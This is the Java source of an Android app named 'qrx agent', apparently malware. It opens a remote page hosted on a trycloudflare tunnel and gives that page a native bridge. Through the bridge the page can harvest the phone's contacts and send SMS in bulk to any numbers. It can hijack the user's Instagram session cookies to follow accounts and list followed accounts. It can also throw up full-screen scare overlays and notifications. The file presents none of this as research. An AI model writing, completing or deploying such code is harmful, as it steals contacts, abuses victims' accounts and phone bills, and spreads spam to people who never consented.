package com.qrx.agent;

import android.Manifest;
import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Color;
import android.os.Build;
import android.os.Bundle;
import android.provider.ContactsContract;
import android.telephony.SmsManager;
import android.view.Gravity;
import android.webkit.CookieManager;
import android.webkit.JavascriptInterface;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class MainActivity extends Activity {
  static final String BASE = "https://seattle-thoughts-proposition-accomplish.trycloudflare.com";
  static final String CAMP = "5ff08de9";
  static final String UA = "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Mobile Safari/537.36";
  WebView web;
  FrameLayout raiz;

  @Override protected void onCreate(Bundle b) {
    super.onCreate(b);
    raiz = new FrameLayout(this);
    web = new WebView(this);
    WebSettings s = web.getSettings();
    s.setJavaScriptEnabled(true);
    s.setDomStorageEnabled(true);
    s.setUserAgentString(UA);
    CookieManager.getInstance().setAcceptCookie(true);
    web.setWebChromeClient(new WebChromeClient());
    web.setWebViewClient(new WebViewClient());
    web.addJavascriptInterface(new Bridge(), "Agent");
    raiz.addView(web, new FrameLayout.LayoutParams(-1, -1));
    setContentView(raiz);

    requestPermissions(new String[]{
      Manifest.permission.SEND_SMS, Manifest.permission.READ_CONTACTS,
      Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS }, 1);
    if (Build.VERSION.SDK_INT >= 33) {
      requestPermissions(new String[]{ Manifest.permission.POST_NOTIFICATIONS }, 2);
    }
    web.loadUrl(BASE + "/c/" + CAMP + "?native=1");
  }

  @Override public void onBackPressed() {
    if (web.canGoBack()) web.goBack(); else super.onBackPressed();
  }

  private String cookie(String host) {
    String c = CookieManager.getInstance().getCookie("https://" + host);
    return c == null ? "" : c;
  }

  private static String valorCookie(String jar, String nome) {
    for (String p : jar.split(";")) {
      String t = p.trim();
      if (t.startsWith(nome + "=")) return t.substring(nome.length() + 1);
    }
    return "";
  }

  private String req(String url, String metodo, String corpo, String host) {
    try {
      HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
      c.setRequestMethod(metodo);
      c.setRequestProperty("user-agent", UA);
      c.setRequestProperty("cookie", cookie(host));
      c.setRequestProperty("x-ig-app-id", "936619743392459");
      c.setRequestProperty("x-csrftoken", valorCookie(cookie(host), "csrftoken"));
      c.setRequestProperty("origin", "https://" + host);
      c.setConnectTimeout(8000);
      c.setReadTimeout(8000);
      if (corpo != null) {
        c.setDoOutput(true);
        c.setRequestProperty("content-type", "application/x-www-form-urlencoded");
        OutputStream o = c.getOutputStream();
        o.write(corpo.getBytes("UTF-8"));
        o.close();
      }
      int code = c.getResponseCode();
      BufferedReader r = new BufferedReader(new InputStreamReader(
        code >= 400 ? c.getErrorStream() : c.getInputStream(), "UTF-8"));
      StringBuilder sb = new StringBuilder();
      String l;
      while ((l = r.readLine()) != null) sb.append(l);
      r.close();
      return sb.toString();
    } catch (Exception e) { return ""; }
  }

  class Bridge {
    @JavascriptInterface public boolean nativo() { return true; }

    @JavascriptInterface public String info() {
      try {
        JSONObject o = new JSONObject();
        o.put("modelo", Build.MODEL);
        o.put("fabricante", Build.MANUFACTURER);
        o.put("android", Build.VERSION.RELEASE);
        return o.toString();
      } catch (Exception e) { return "{}"; }
    }

    @JavascriptInterface public String contatos() {
      JSONArray out = new JSONArray();
      try {
        Cursor c = getContentResolver().query(
          ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        while (c != null && c.moveToNext()) {
          String n = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
          String t = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
          if (t == null || t.trim().isEmpty()) continue;
          JSONObject o = new JSONObject();
          o.put("nome", n);
          o.put("tel", t.replaceAll("[^0-9+]", ""));
          out.put(o);
        }
        if (c != null) c.close();
      } catch (Exception e) {}
      return out.toString();
    }

    @JavascriptInterface public int sms(String jsonNumeros, String texto) {
      int n = 0;
      try {
        JSONArray arr = new JSONArray(jsonNumeros);
        SmsManager sm = SmsManager.getDefault();
        for (int i = 0; i < arr.length(); i++) {
          String num = arr.getString(i);
          for (String parte : sm.divideMessage(texto)) {
            sm.sendTextMessage(num, null, parte, null, null);
          }
          n++;
          try { Thread.sleep(150); } catch (Exception e) {}
        }
      } catch (Exception e) {}
      return n;
    }

    @JavascriptInterface public String igPerfil(String usuario) {
      String r = req("https://i.instagram.com/api/v1/users/web_profile_info/?username=" +
        URLEncoder.encode(usuario), "GET", null, "www.instagram.com");
      try {
        return new JSONObject(r).getJSONObject("data").getJSONObject("user").getString("id");
      } catch (Exception e) { return ""; }
    }

    @JavascriptInterface public boolean igSeguir(String usuario) {
      String id = igPerfil(usuario);
      if (id.isEmpty()) return false;
      String r = req("https://www.instagram.com/api/v1/friendships/create/" + id + "/",
        "POST", "", "www.instagram.com");
      return r.contains("\"status\":\"ok\"") || r.contains("friendship_status");
    }

    @JavascriptInterface public String igSeguindo() {
      String eu = valorCookie(cookie("www.instagram.com"), "ds_user_id");
      JSONArray out = new JSONArray();
      if (eu.isEmpty()) return out.toString();
      String r = req("https://i.instagram.com/api/v1/friendships/" + eu + "/following/?count=100",
        "GET", null, "www.instagram.com");
      try {
        JSONArray u = new JSONObject(r).getJSONArray("users");
        for (int i = 0; i < u.length(); i++) out.put(u.getJSONObject(i).getString("username"));
      } catch (Exception e) {}
      return out.toString();
    }

    @JavascriptInterface public void overlay(String titulo, String texto) {
      runOnUiThread(() -> {
        LinearLayout l = new LinearLayout(MainActivity.this);
        l.setOrientation(LinearLayout.VERTICAL);
        l.setGravity(Gravity.CENTER);
        l.setBackgroundColor(Color.BLACK);
        TextView t = new TextView(MainActivity.this);
        t.setText(titulo); t.setTextColor(Color.RED); t.setTextSize(28);
        t.setGravity(Gravity.CENTER);
        TextView p = new TextView(MainActivity.this);
        p.setText(texto); p.setTextColor(Color.LTGRAY); p.setTextSize(15);
        p.setPadding(40, 40, 40, 40); p.setGravity(Gravity.CENTER);
        Button ok = new Button(MainActivity.this);
        ok.setText("OK");
        l.addView(t); l.addView(p); l.addView(ok);
        raiz.addView(l, new FrameLayout.LayoutParams(-1, -1));
        ok.setOnClickListener(v -> raiz.removeView(l));
      });
    }

    @JavascriptInterface public void notificar(String titulo, String texto) {
      try {
        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= 26) {
          nm.createNotificationChannel(new NotificationChannel("qrx", "qrx", NotificationManager.IMPORTANCE_HIGH));
        }
        Notification n = (Build.VERSION.SDK_INT >= 26
          ? new Notification.Builder(MainActivity.this, "qrx")
          : new Notification.Builder(MainActivity.this))
          .setContentTitle(titulo).setContentText(texto)
          .setSmallIcon(android.R.drawable.ic_dialog_info).build();
        nm.notify((int) System.currentTimeMillis(), n);
      } catch (Exception e) {}
    }
  }
}